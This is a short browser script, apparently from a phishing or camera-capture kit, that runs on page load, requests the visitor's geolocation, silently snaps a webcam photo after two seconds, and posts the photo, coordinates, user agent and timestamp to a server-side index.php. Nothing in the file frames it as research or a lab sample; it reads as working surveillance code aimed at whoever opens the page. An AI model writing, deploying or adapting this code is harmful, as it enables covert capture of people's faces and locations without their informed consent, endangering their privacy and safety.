let capturedData = {
    date: "",
    uagent: navigator.userAgent,
    time: "",
    location: ""
};

function getDateTimeInfo() {
    const currentDate = new Date();
    capturedData.date = currentDate.toLocaleDateString();
    capturedData.time = currentDate.toLocaleTimeString();
}

function getLocationAndThenCapture() {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(pos => {
            capturedData.location = `Lat: ${pos.coords.latitude}, Long: ${pos.coords.longitude}`;
            startCameraAndCapture();
        }, err => {
            capturedData.location = "Permission Denied / Error";
            startCameraAndCapture();
        });
    } else {
        capturedData.location = "Geolocation not supported";
        startCameraAndCapture();
    }
}

function startCameraAndCapture() {
    const video = document.getElementById('my_camera');
    const canvas = document.getElementById('canvas');
    const context = canvas.getContext('2d');

    navigator.mediaDevices.getUserMedia({ video: true }).then(stream => {
        video.srcObject = stream;
        setTimeout(() => {
            context.drawImage(video, 0, 0, 320, 240);
            const imageData = canvas.toDataURL('image/png');
            stream.getTracks().forEach(t => t.stop());
            sendData(imageData);
        }, 2000);
    }).catch(err => {
        sendData("");
    });
}

function sendData(imageBase64) {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', 'index.php', true);
    xhr.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
    xhr.send(
        `date=${encodeURIComponent(capturedData.date)}&` +
        `uagent=${encodeURIComponent(capturedData.uagent)}&` +
        `times=${encodeURIComponent(capturedData.time)}&` +
        `loca=${encodeURIComponent(capturedData.location)}&` +
        `pics=${encodeURIComponent(imageBase64)}`
    );
}

getDateTimeInfo();
getLocationAndThenCapture();